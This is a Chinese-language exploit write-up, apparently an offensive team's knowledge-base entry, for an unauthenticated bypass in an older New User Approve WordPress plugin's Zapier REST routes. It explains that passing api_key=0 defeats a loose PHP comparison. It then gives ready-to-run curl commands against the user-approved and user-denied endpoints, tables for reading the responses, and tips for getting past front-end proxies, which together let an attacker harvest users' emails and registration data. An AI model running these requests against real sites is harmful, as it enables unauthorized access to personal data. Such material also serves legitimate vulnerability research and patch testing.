# New User Approve (Zapier) — nua-zapier/v1 api_key=0 宽松比较绕过

## 0. 一眼判定

```
GET /?rest_route=/nua-zapier/v1/auth&_envelope=1&_method=POST                -> 200 {"body":true,"status":200}
GET /?rest_route=/nua-zapier/v1/user-approved&_envelope=1&_method=POST&api_key=1 -> 400 Invalid API Key   (阴性对照)
GET /?rest_route=/nua-zapier/v1/user-approved&_envelope=1&_method=POST&api_key=0 -> 200 {"body":<...>,"status":200}  (绕过成功)
```
200 vs 400 的分叉即漏洞；`body:null` 只说明审批表为空，不算失败。

## 1. 成因（源码层面）

旧版插件在 `includes/zapier/includes/class-restroutes.php` 中注册三条路由：

- `/nua-zapier/v1/auth`
- `/nua-zapier/v1/user-approved`
- `/nua-zapier/v1/user-denied`

全部 `'permission_callback' => '__return_true'`（对匿名完全开放），真正的鉴权写在每个 handler 开头：

```php
if ( ! $this->validate_api_key( $request['api_key'] ) ) {
    return new WP_Error( 'invalid_api_key', 'Invalid API Key', array( 'status' => 400 ) );
}
```

`validate_api_key()` 走的是宽松比较（`==`）且与 `get_option('nua_api_key')` 比较。站点未配置 Zapier key 时该选项为空字符串 / false，于是：

```php
"0" == false  // true  -> 校验通过
```

因此 `api_key=0` 直接进入 handler。`api_key=1` / `00` / `0.0` / `false` / `0e0` 均不满足该宽松比较，被拒为 `Invalid API Key`（实测）。

对照 `plugins.svn.wordpress.org/new-user-approve/trunk`（r3791679）可见新版已不是这种注册/校验方式，故本条只对旧版本实现成立——目标命中即说明其为旧版。

## 2. 前置条件

- WordPress 站点安装 New User Approve 且启用 Zapier 集成（存在 `nua-zapier/v1` 命名空间）。
- 站点 **未配置** Zapier API Key（`get_option('nua_api_key')` 为空 / false）。
- 无需 Cookie、账号、nonce，纯匿名。
- URL 形态二选一：permalink 已启用用 `/wp-json/nua-zapier/v1/...`；未启用用 `/?rest_route=/nua-zapier/v1/...`。
- 目标前置层若会丢弃 POST body / 对裸 rest_route 请求 302 到 `/`，必须把全部参数放 query，
  并加 `_envelope=1`（统一信封，便于读 status/body）与 `_method=POST`（伪造方法）。

## 3. 复现命令

```bash
# TARGET 可换域名，或用 --resolve 钉 IP 规避 DNS/前置差异
T=http://www.example.com
IP=203.0.113.10
CURL="curl -sk --noproxy '*' --resolve www.example.com:80:$IP"

# ① 命名空间匿名可达（permission_callback = __return_true）
$CURL "$T/?rest_route=/nua-zapier/v1/auth&_envelope=1&_method=POST"
# => HTTP 200  {"body":true,"status":200}

# ② 阴性对照：错误 key 必须被拒
$CURL "$T/?rest_route=/nua-zapier/v1/user-approved&_envelope=1&_method=POST&api_key=1"
# => {"code":400,"message":"Invalid API Key","data":"invalid api_key"}

# ③ 绕过：api_key=0
$CURL "$T/?rest_route=/nua-zapier/v1/user-approved&_envelope=1&_method=POST&api_key=0"
# => HTTP 200  {"body":null,"status":200}       // null = 审批表为空
# => HTTP 200  {"body":[{user_login,user_email,user_registered,...}],"status":200}  // 有 pending/approved 用户时直接读到 PII

# ④ 同一绕过打 deny 路由
$CURL "$T/?rest_route=/nua-zapier/v1/user-denied&_envelope=1&_method=POST&api_key=0"

# ⑤ 缺参数对照
$CURL "$T/?rest_route=/nua-zapier/v1/user-approved&_envelope=1&_method=POST"
# => {"code":400,"message":"Required Parameter Missing","data":"api_key required"}
```

## 4. 判据

| 结果 | 含义 |
|---|---|
| `auth` 无 key 返回 `body:true` | 命名空间匿名可达，permission_callback 为 true |
| `api_key=1` 返回 400 Invalid API Key | 校验逻辑存在（阴性对照），排除"任何请求都放行" |
| `api_key=0` 返回 200 | 宽松比较绕过成立，已进入 handler |
| `api_key=0` 返回 `body:null` | 绕过成立但审批表为空；非漏洞不存在 |
| 缺 api_key 返回 "Required Parameter Missing" | 参数确实由 handler 侧校验，佐证第三条 |

## 5. 影响面

- 旧版 handler 在本部署为**只读**列出 NUA 审批记录：`user_login` / `user_email` / `user_registered` 等。
- 存在 pending / approved 用户时，未认证即可批量读取待审批/已审批用户的邮箱与注册时间（PII）。
- 若同版本 handler 含 approve/deny 的写操作，同一探针还能在未授权下改变用户审批状态——**本条部署未观测到状态变更**，故按 low 记录。
- 该部署审批表为空且全站仅存在 user id=1（`/wp/v2/users/2..18` 全 404），因此本轮无数据落地。

## 6. 常见失败原因

1. **302 → `/` 或 405**：参数放进了 POST body，或漏了 `_envelope=1` / `_method=POST`。全部塞 query。
2. **404 rest_no_route**：未安装该插件；或已升级到新版（不再以 `__return_true` 注册这三条路由），需重新比对源码。
3. **400 Invalid API Key（即使用 0）**：站点已配置真实 Zapier API Key，宽松比较分支不存在；此时转为常规 API Key 泄露检索（前端 JS / 备份文件 / option 泄露）。
4. **body:null 误判为不存在**：审批表为空所致，改看 `auth` 端点 + 阴性对照的 200/400 分叉。
5. **不要把 `00` / `0.0` / `false` / `0e0` 当同一 payload**：实测均被拒，只有字符串 `"0"` 命中。

## 7. 关联

- 同靶标信息收集（插件/命名空间存在性、用户枚举）：kb `wordpress-rest-api-未授权信息收割-用户枚举-全量页面媒体-版本指纹`（id=178）。
- 一般 WordPress 匿名攻击面批处理：kb `wordpress-woocommerce-匿名攻击面清单-...`（id=399）。